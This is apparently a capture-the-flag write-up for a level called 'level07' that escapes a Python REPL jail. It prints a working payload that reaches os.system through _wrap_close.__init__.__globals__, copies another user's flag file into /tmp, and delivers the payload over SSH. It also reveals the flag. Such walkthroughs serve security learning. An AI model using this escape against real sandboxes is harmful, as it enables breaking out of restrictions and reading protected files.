# level07

Flag: `fiumuikeil8rung8ahcuiperb`

**Step 1.** Log in as `level07`. The login shell is the jail itself, a
Python REPL called "Session validator" that filters names and imports.

**What we find.** Direct calls to `import`, `open` or `os` are blocked.
Python objects still carry `__globals__` on any bound method, so any
function reached through the object graph exposes its own module.

**Step 2.** Build a payload that reaches `os.system` through
`_wrap_close`, whose `__init__` lives in `os.py`:

```python
[c for c in ().__class__.__base__.__subclasses__()
      if c.__name__ == '_wrap_close'][0].__init__.__globals__['system'](
   'cat /home/flag07/.flag > /tmp/f07 && chmod 644 /tmp/f07')
```

**Step 3.** Feed the payload over a non tty SSH session:

```bash
PAYLOAD='[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == "_wrap_close"][0].__init__.__globals__["system"]("cat /home/flag07/.flag > /tmp/f07 && chmod 644 /tmp/f07")'
printf '%s\n' "$PAYLOAD" | ssh -T -p 4242 level07@<vm>
```

**Step 4.** Read the file from any other user:

```bash
ssh -p 4242 level00@<vm> 'cat /tmp/f07'
# fiumuikeil8rung8ahcuiperb
```
